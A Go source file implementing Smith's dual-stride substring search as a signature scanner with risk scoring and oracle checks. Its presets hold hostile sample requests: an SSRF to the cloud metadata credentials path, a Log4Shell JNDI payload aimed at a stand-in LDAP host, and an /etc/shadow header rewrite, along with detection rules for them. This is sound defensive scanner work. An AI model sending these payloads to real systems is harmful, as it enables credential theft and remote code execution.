// Package smithsearch implements Paul D. Smith's (1991) dual-stride substring
// search algorithm ("Experiments with a Very Fast Substring Search Algorithm",
// Software: Practice and Experience 21(10):1065-1074), advancing every window
// by max(BMH[T[i+m-1]], QS[T[i+m]]) using both Boyer-Moore-Horspool and Sunday
// Quick-Search shift tables with zero external dependencies.
package smithsearch

import (
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"math"
	"strings"
)

// PrimitiveOrdinal marks smithsearch as RawGo's 501st standalone primitive,
// opening the 500+ Era.
const PrimitiveOrdinal = 501

// ErrInvalidSmithSpec indicates an invalid Smith dual-stride scanner specification.
var ErrInvalidSmithSpec = errors.New("smithsearch: invalid specification")

// SmithSignatureRule defines one byte signature rule scanned via Smith's dual shift tables.
type SmithSignatureRule struct {
	SigID      string  `json:"sig_id"`
	Pattern    string  `json:"pattern"`
	Severity   string  `json:"severity"` // "info", "warn", "critical"
	RiskWeight float64 `json:"risk_weight"`
}

// SmithSearchSpec configures a multi-rule Smith dual-stride stream certification run.
type SmithSearchSpec struct {
	ScannerName string               `json:"scanner_name"`
	Preset      string               `json:"preset"`
	Payload     string               `json:"payload"`
	RiskCap     float64              `json:"risk_cap"`
	Rules       []SmithSignatureRule `json:"rules"`
}

// SmithRuleStat records per-signature dual-table stride and comparison telemetry.
type SmithRuleStat struct {
	SigID                string  `json:"sig_id"`
	Pattern              string  `json:"pattern"`
	PatternLenM          int     `json:"pattern_len_m"`
	Severity             string  `json:"severity"`
	WindowsAligned       int     `json:"windows_aligned"`
	BMHWonCount          int     `json:"bmh_won_count"`
	QSWonCount           int     `json:"qs_won_count"`
	TiedStrideCount      int     `json:"tied_stride_count"`
	DualGainStepsOverBMH int     `json:"dual_gain_steps_over_bmh"`
	DualGainStepsOverQS  int     `json:"dual_gain_steps_over_qs"`
	MeanStrideLength     float64 `json:"mean_stride_length"`
	MatchesFound         int     `json:"matches_found"`
	ByteComparisons      int     `json:"byte_comparisons"`
	NaiveWorstComps      int     `json:"naive_worst_comps"`
	SavedVsNaiveComps    int     `json:"saved_vs_naive_comps"`
}

// SmithSearchReport summarizes Smith (1991) max(BMH, QS) dual-stride stream certification.
type SmithSearchReport struct {
	ProofID                  string          `json:"proof_id"`
	PrimitiveOrdinal         int             `json:"primitive_ordinal"`
	ScannerName              string          `json:"scanner_name"`
	Preset                   string          `json:"preset"`
	SignaturesCount          int             `json:"signatures_count"`
	StreamBytesN             int             `json:"stream_bytes_n"`
	TotalWindowsAligned      int             `json:"total_windows_aligned"`
	TotalBMHWonWindows       int             `json:"total_bmh_won_windows"`
	TotalQSWonWindows        int             `json:"total_qs_won_windows"`
	TotalTiedStrideWindows   int             `json:"total_tied_stride_windows"`
	TotalDualGainOverBMH     int             `json:"total_dual_gain_over_bmh"`
	TotalDualGainOverQS      int             `json:"total_dual_gain_over_qs"`
	OverallMeanStrideLength  float64         `json:"overall_mean_stride_length"`
	TotalByteComparisons     int             `json:"total_byte_comparisons"`
	TotalNaiveWorstComps     int             `json:"total_naive_worst_comps"`
	SavedVsNaiveComps        int             `json:"saved_vs_naive_comps"`
	MeanComparisonsPerByte   float64         `json:"mean_comparisons_per_byte"`
	TotalMatchesFound        int             `json:"total_matches_found"`
	WarnMatchesCount         int             `json:"warn_matches_count"`
	CriticalMatchesCount     int             `json:"critical_matches_count"`
	WeightedRiskScore        float64         `json:"weighted_risk_score"`
	RiskCap                  float64         `json:"risk_cap"`
	RiskUtilizationPct       float64         `json:"risk_utilization_pct"`
	ClampedRiskRingPct       int             `json:"clamped_risk_ring_pct"`
	DualMaxDominanceSoundOK  bool            `json:"dual_max_dominance_sound_ok"`
	SublinearStrideSavedOK   bool            `json:"sublinear_stride_saved_ok"`
	BruteForceOracleExactOK  bool            `json:"brute_force_oracle_exact_ok"`
	AssuranceScorePct        int             `json:"assurance_score_pct"`
	Diagnostic               string          `json:"diagnostic"`
	RuleStats                []SmithRuleStat `json:"rule_stats"`
	Verdict                  string          `json:"verdict"`
	GateSmithSafe            bool            `json:"gate_smith_safe"`
	ProofDigestSHA256        string          `json:"proof_digest_sha256"`
}

// SmithTables stores the precomputed Horspool (BMH) and Sunday Quick-Search (QS) shift tables.
type SmithTables struct {
	Pattern []byte
	BMH     [256]int
	QS      [256]int
}

// BuildSmithTables precomputes both BMH (m-1 rightmost interior) and QS (m lookahead) tables in O(m + |Sigma|).
func BuildSmithTables(pattern []byte) (SmithTables, error) {
	m := len(pattern)
	if m == 0 {
		return SmithTables{}, fmt.Errorf("%w: empty pattern", ErrInvalidSmithSpec)
	}
	var st SmithTables
	st.Pattern = append([]byte(nil), pattern...)
	for c := 0; c < 256; c++ {
		st.BMH[c] = m
		st.QS[c] = m + 1
	}
	for j := 0; j < m-1; j++ {
		st.BMH[pattern[j]] = m - 1 - j
	}
	for j := 0; j < m; j++ {
		st.QS[pattern[j]] = m - j
	}
	return st, nil
}

// SmithScanResult captures match indices and dual-stride telemetry for a single pattern scan.
type SmithScanResult struct {
	Matches              []int
	WindowsAligned       int
	BMHWonCount          int
	QSWonCount           int
	TiedStrideCount      int
	DualGainStepsOverBMH int
	DualGainStepsOverQS  int
	TotalStrideSteps     int
	ByteComparisons      int
	DualDominanceSoundOK bool
}

// SmithIndexAll scans text for all occurrences of pattern using Smith's max(BMH[T[i+m-1]], QS[T[i+m]]) shift.
func SmithIndexAll(text, pattern []byte) (SmithScanResult, error) {
	tbl, err := BuildSmithTables(pattern)
	if err != nil {
		return SmithScanResult{}, err
	}
	n := len(text)
	m := len(tbl.Pattern)
	res := SmithScanResult{DualDominanceSoundOK: true}
	if m > n {
		return res, nil
	}

	i := 0
	for i <= n-m {
		res.WindowsAligned++

		// Guarded character verification: last byte -> first byte -> interior 1..m-2
		matched := false
		res.ByteComparisons++
		if text[i+m-1] == tbl.Pattern[m-1] {
			if m == 1 {
				matched = true
			} else {
				res.ByteComparisons++
				if text[i] == tbl.Pattern[0] {
					matched = true
					for k := 1; k < m-1; k++ {
						res.ByteComparisons++
						if text[i+k] != tbl.Pattern[k] {
							matched = false
							break
						}
					}
				}
			}
		}
		if matched {
			res.Matches = append(res.Matches, i)
		}

		sBMH := tbl.BMH[text[i+m-1]]
		sQS := 1
		if i+m < n {
			sQS = tbl.QS[text[i+m]]
		} else {
			// At the final window i == n-m there is no T[i+m] lookahead; BMH shift exits cleanly.
			sQS = sBMH
		}

		stride := max(sBMH, sQS)
		if stride < 1 || stride < sBMH || stride < sQS {
			res.DualDominanceSoundOK = false
			stride = max(1, stride)
		}
		if sBMH > sQS {
			res.BMHWonCount++
			res.DualGainStepsOverQS += sBMH - sQS
		} else if sQS > sBMH {
			res.QSWonCount++
			res.DualGainStepsOverBMH += sQS - sBMH
		} else {
			res.TiedStrideCount++
		}
		res.TotalStrideSteps += stride
		i += stride
	}
	return res, nil
}

func naiveIndexAll(text, pattern []byte) []int {
	n, m := len(text), len(pattern)
	if m == 0 || m > n {
		return nil
	}
	var out []int
	for i := 0; i <= n-m; i++ {
		ok := true
		for j := 0; j < m; j++ {
			if text[i+j] != pattern[j] {
				ok = false
				break
			}
		}
		if ok {
			out = append(out, i)
		}
	}
	return out
}

// PresetSmithSearchSpec returns deterministic production-representative presets for Smith (1991) dual-stride scanning.
func PresetSmithSearchSpec(preset, scannerName string) SmithSearchSpec {
	name := strings.TrimSpace(scannerName)
	if name == "" {
		name = "smith-dualstride-v74"
	}
	p := strings.TrimSpace(preset)
	if p == "" {
		p = "certified_smith_dualstride_clean"
	}

	baseClean := strings.Repeat(
		"GET /api/v2/releases/current HTTP/1.1\r\nHost: edge-alpha.rawxforge.internal\r\nX-Forwarded-Proto: https\r\nAccept: application/json\r\nUser-Agent: RawGoEdgeProbe/2.4\r\n\r\n",
		5,
	)

	switch p {
	case "elevated_smith_stride_warn":
		payload := baseClean +
			"X-Original-URL: /admin/console/debug?trace=verbose\r\n" +
			"X-Rewrite-URL: /internal/upstream/retry-backoff\r\n" +
			baseClean +
			"X-Original-URL: /admin/console/metrics\r\n"
		return SmithSearchSpec{
			ScannerName: name,
			Preset:      p,
			Payload:     payload,
			RiskCap:     100.0,
			Rules: []SmithSignatureRule{
				{SigID: "SM-HDR-REWRITE", Pattern: "X-Original-URL:", Severity: "warn", RiskWeight: 32.0},
				{SigID: "SM-IMDS-V1", Pattern: "169.254.169.254/latest/meta-data", Severity: "critical", RiskWeight: 75.0},
				{SigID: "SM-PROTO-HTTPS", Pattern: "X-Forwarded-Proto: https", Severity: "info", RiskWeight: 2.0},
			},
		}

	case "critical_smith_signature_breach":
		payload := baseClean +
			"GET /proxy?dest=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1\r\n" +
			"Cookie: session=${jndi:ldap://198.51.100.77:1389/ExploitClass}\r\n" +
			"X-Original-URL: /etc/shadow\r\n"
		return SmithSearchSpec{
			ScannerName: name,
			Preset:      p,
			Payload:     payload,
			RiskCap:     100.0,
			Rules: []SmithSignatureRule{
				{SigID: "SM-IMDS-V1", Pattern: "169.254.169.254/latest/meta-data", Severity: "critical", RiskWeight: 70.0},
				{SigID: "SM-JNDI-RCE", Pattern: "${jndi:ldap://", Severity: "critical", RiskWeight: 75.0},
				{SigID: "SM-HDR-REWRITE", Pattern: "X-Original-URL:", Severity: "warn", RiskWeight: 28.0},
			},
		}

	default:
		return SmithSearchSpec{
			ScannerName: name,
			Preset:      "certified_smith_dualstride_clean",
			Payload:     baseClean,
			RiskCap:     100.0,
			Rules: []SmithSignatureRule{
				{SigID: "SM-IMDS-V1", Pattern: "169.254.169.254/latest/meta-data", Severity: "critical", RiskWeight: 70.0},
				{SigID: "SM-JNDI-RCE", Pattern: "${jndi:ldap://", Severity: "critical", RiskWeight: 75.0},
				{SigID: "SM-PROTO-HTTPS", Pattern: "X-Forwarded-Proto: https", Severity: "info", RiskWeight: 2.5},
			},
		}
	}
}

// CertifySmithSearch executes Smith's dual-stride scanner across all configured signature rules
// and cross-checks every match list against a deterministic brute-force oracle.
func CertifySmithSearch(spec SmithSearchSpec) (*SmithSearchReport, error) {
	name := strings.TrimSpace(spec.ScannerName)
	if name == "" {
		name = "smith-dualstride-v74"
	}
	if len(spec.Payload) == 0 {
		return nil, fmt.Errorf("%w: empty payload stream", ErrInvalidSmithSpec)
	}
	if len(spec.Rules) == 0 {
		return nil, fmt.Errorf("%w: at least one signature rule is required", ErrInvalidSmithSpec)
	}
	riskCap := spec.RiskCap
	if riskCap <= 0 || math.IsNaN(riskCap) || math.IsInf(riskCap, 0) {
		riskCap = 100.0
	}

	text := []byte(spec.Payload)
	n := len(text)

	var (
		stats            = make([]SmithRuleStat, 0, len(spec.Rules))
		totWindows       int
		totBMHWon        int
		totQSWon         int
		totTied          int
		totGainOverBMH   int
		totGainOverQS    int
		totStrideSteps   int
		totComps         int
		totNaive         int
		totMatches       int
		warnMatches      int
		critMatches      int
		riskScore        float64
		allDominanceOK   = true
		allOracleExactOK = true
	)

	for idx, r := range spec.Rules {
		pat := r.Pattern
		if len(pat) == 0 {
			return nil, fmt.Errorf("%w: rule %d has empty pattern", ErrInvalidSmithSpec, idx)
		}
		sigID := strings.TrimSpace(r.SigID)
		if sigID == "" {
			sigID = fmt.Sprintf("SM-RULE-%02d", idx+1)
		}
		sev := strings.ToLower(strings.TrimSpace(r.Severity))
		if sev != "warn" && sev != "critical" {
			sev = "info"
		}
		w := r.RiskWeight
		if w < 0 || math.IsNaN(w) || math.IsInf(w, 0) {
			w = 0
		}

		patBytes := []byte(pat)
		scanRes, err := SmithIndexAll(text, patBytes)
		if err != nil {
			return nil, err
		}
		oracle := naiveIndexAll(text, patBytes)
		if len(scanRes.Matches) != len(oracle) {
			allOracleExactOK = false
		} else {
			for k := range scanRes.Matches {
				if scanRes.Matches[k] != oracle[k] {
					allOracleExactOK = false
					break
				}
			}
		}
		if !scanRes.DualDominanceSoundOK {
			allDominanceOK = false
		}

		m := len(patBytes)
		naiveWorst := 0
		if n >= m {
			naiveWorst = m * (n - m + 1)
		}
		saved := max(0, naiveWorst-scanRes.ByteComparisons)
		meanStride := 0.0
		if scanRes.WindowsAligned > 0 {
			meanStride = math.Round((float64(scanRes.TotalStrideSteps)/float64(scanRes.WindowsAligned))*1000.0) / 1000.0
		}

		hits := len(scanRes.Matches)
		totWindows += scanRes.WindowsAligned
		totBMHWon += scanRes.BMHWonCount
		totQSWon += scanRes.QSWonCount
		totTied += scanRes.TiedStrideCount
		totGainOverBMH += scanRes.DualGainStepsOverBMH
		totGainOverQS += scanRes.DualGainStepsOverQS
		totStrideSteps += scanRes.TotalStrideSteps
		totComps += scanRes.ByteComparisons
		totNaive += naiveWorst
		totMatches += hits

		switch sev {
		case "warn":
			warnMatches += hits
		case "critical":
			critMatches += hits
		}
		riskScore += float64(hits) * w

		stats = append(stats, SmithRuleStat{
			SigID:                sigID,
			Pattern:              pat,
			PatternLenM:          m,
			Severity:             sev,
			WindowsAligned:       scanRes.WindowsAligned,
			BMHWonCount:          scanRes.BMHWonCount,
			QSWonCount:           scanRes.QSWonCount,
			TiedStrideCount:      scanRes.TiedStrideCount,
			DualGainStepsOverBMH: scanRes.DualGainStepsOverBMH,
			DualGainStepsOverQS:  scanRes.DualGainStepsOverQS,
			MeanStrideLength:     meanStride,
			MatchesFound:         hits,
			ByteComparisons:      scanRes.ByteComparisons,
			NaiveWorstComps:      naiveWorst,
			SavedVsNaiveComps:    saved,
		})
	}

	overallMeanStride := 0.0
	if totWindows > 0 {
		overallMeanStride = math.Round((float64(totStrideSteps)/float64(totWindows))*1000.0) / 1000.0
	}
	savedTot := max(0, totNaive-totComps)
	meanPerByte := math.Round((float64(totComps)/float64(max(1, n*len(spec.Rules))))*10000.0) / 10000.0
	sublinearOK := totNaive == 0 || (totComps < totNaive && overallMeanStride > 1.0)

	riskScore = math.Round(riskScore*100.0) / 100.0
	utilPct := math.Round((riskScore/riskCap)*1000.0) / 10.0
	ringPct := int(math.Round(min(100.0, max(0.0, utilPct))))

	verdict := "CERTIFIED_SMITH_DUALSTRIDE_CLEAN"
	gateSafe := true
	score := 99
	if !allDominanceOK || !allOracleExactOK || critMatches > 0 || riskScore > riskCap {
		verdict = "CRITICAL_SMITH_SIGNATURE_BREACH"
		gateSafe = false
		score = 32
	} else if warnMatches > 0 || utilPct >= 50.0 {
		verdict = "WARN_SMITH_SIGNATURE_DRIFT"
		gateSafe = true
		score = 83
	}

	diag := fmt.Sprintf(
		"Smith(1991) max(BMH,QS): rules=%d bytes=%d windows=%d (BMH_won=%d QS_won=%d tied=%d +BMH=%d +QS=%d mean_stride=%.2f) comps=%d/%d risk=%.1f/%.1f (%s)",
		len(stats), n, totWindows, totBMHWon, totQSWon, totTied, totGainOverBMH, totGainOverQS,
		overallMeanStride, totComps, totNaive, riskScore, riskCap, verdict,
	)

	h := sha256.New()
	_, _ = fmt.Fprintf(h, "smithsearch:v1:%d:%s:%s:%d:%d:%d:%d:%d:%.2f:%t:%t:%s",
		PrimitiveOrdinal, name, spec.Preset, n, totWindows, totComps, totBMHWon, totQSWon,
		riskScore, allDominanceOK, allOracleExactOK, verdict)
	for _, rs := range stats {
		_, _ = fmt.Fprintf(h, "|%s:%d:%d:%d:%d", rs.SigID, rs.MatchesFound, rs.ByteComparisons, rs.BMHWonCount, rs.QSWonCount)
	}
	digest := hex.EncodeToString(h.Sum(nil))

	return &SmithSearchReport{
		ProofID:                 "smth_" + digest[:12],
		PrimitiveOrdinal:        PrimitiveOrdinal,
		ScannerName:             name,
		Preset:                  spec.Preset,
		SignaturesCount:         len(stats),
		StreamBytesN:            n,
		TotalWindowsAligned:     totWindows,
		TotalBMHWonWindows:      totBMHWon,
		TotalQSWonWindows:       totQSWon,
		TotalTiedStrideWindows:  totTied,
		TotalDualGainOverBMH:    totGainOverBMH,
		TotalDualGainOverQS:     totGainOverQS,
		OverallMeanStrideLength: overallMeanStride,
		TotalByteComparisons:    totComps,
		TotalNaiveWorstComps:    totNaive,
		SavedVsNaiveComps:       savedTot,
		MeanComparisonsPerByte:  meanPerByte,
		TotalMatchesFound:       totMatches,
		WarnMatchesCount:        warnMatches,
		CriticalMatchesCount:    critMatches,
		WeightedRiskScore:       riskScore,
		RiskCap:                 riskCap,
		RiskUtilizationPct:      utilPct,
		ClampedRiskRingPct:      ringPct,
		DualMaxDominanceSoundOK: allDominanceOK,
		SublinearStrideSavedOK:  sublinearOK,
		BruteForceOracleExactOK: allOracleExactOK,
		AssuranceScorePct:       score,
		Diagnostic:              diag,
		RuleStats:               stats,
		Verdict:                 verdict,
		GateSmithSafe:           gateSafe,
		ProofDigestSHA256:       digest,
	}, nil
}
